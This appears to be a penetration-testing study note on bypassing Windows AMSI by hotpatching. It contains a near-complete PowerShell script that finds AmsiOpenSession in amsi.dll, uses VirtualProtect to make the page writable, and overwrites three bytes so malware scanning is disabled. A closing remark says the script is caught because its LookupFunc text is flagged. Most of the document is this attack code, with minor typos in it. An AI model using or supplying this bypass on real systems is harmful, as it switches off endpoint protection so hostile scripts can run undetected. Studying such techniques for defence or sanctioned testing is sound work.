# Binary Patching (Hotpatching)

* In Windows, all memory is divided into 0x1000-byte pages. A memory protection setting is applied to each page
  * Use _**!vprot**_ in WinDbg to check memory protection setting
  * _**PAGE\_EXECUTE\_READ (0x20)**_ : can read and execute the code
  * _**PAGE\_EXECUTE\_READWRITE (0x40)**_ : can read, write and execute the code
* Check the _**AmsiOpenSession**_ and overwrite _**TEST RDX,RDX**_ with _**XOR RAX,RAX**_
* 3 steps
  * Obtain the memory address of _**AmsiOpenSession**_
  * Modify the memory permissions
  * Modify 3 bytes at that location

```powershell
function LookupFunc {
    Param ($moduleName, $functionName)
    $assem = ([AppDomain]::CurrentDomain.GetAssemblies() |
    Where-Object { $_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1].
        Equals('System.dll') }).GetType('Microsoft.Win32.UnsafeNativeMethods')
    $tmp=@()
    $assem.GetMethods() | ForEach-Object {If($_.Name -eq "GetProcAddress") {$tmp+=$_}} return $tmp[0].Invoke($null, @(($assem.GetMethod('GetModuleHandle')).Invoke($null,@($moduleName)), $functionName))
}

function getDelegateType {
    Param (
        [Parameter(Position = 0, Mandatory = $True)] [Type[]] $func,
        [Parameter(Position = 1)] [Type] $delType = [Void]
    )
    
    $type = [AppDomain]::CurrentDomain.DefineDynamicAssembly((New-Object System.Reflection.AssemblyName('ReflectedDelegate')),
[System.Reflection.Emit.AssemblyBuilderAccess]::Run). DefineDynamicModule('InMemoryModule', $false).
DefineType('MyDelegateType', 'Class, Public, Sealed, AnsiClass, AutoClass', [System.MulticastDelegate])

    $type.DefineConstructor('RTSpecialName, HideBySig, Public',
[System.Reflection.CallingConventions]::Standard, $func). SetImplementationFlags('Runtime, Managed')

    $type.DefineMethod('Invoke', 'Public, HideBySig, NewSlot, Virtual', $delType, $func).
SetImplementationFlags('Runtime, Managed')

    return $type.CreateType()
}

# Find out the address of AmsiOpenSession in amsi.dll 
[IntPtr]$funcAddr = LookupFunc amsi.dll AmsiOpenSession
$oldProtectionBuffer = 0
$vp=[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((LookupFun c kernel32.dll VirtualProtect), (getDelegateType @([IntPtr], [UInt32], [UInt32], [UInt32].MakeByRefType()) ([Bool])))
$vp.Invoke($funcAddr, 3, 0x40, [ref]$oldProtectionBuffer)
$buf = [Byte[]] (0x48, 0x31, 0xC0)
[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $funcAddr, 3)
$vp.Invoke($funcAddr, 3, 0x20, [ref]$oldProtectionBuffer)
```

<mark style="color:red;">**It's not working since LookupFunc has been flagged by malicious content !!!**</mark>
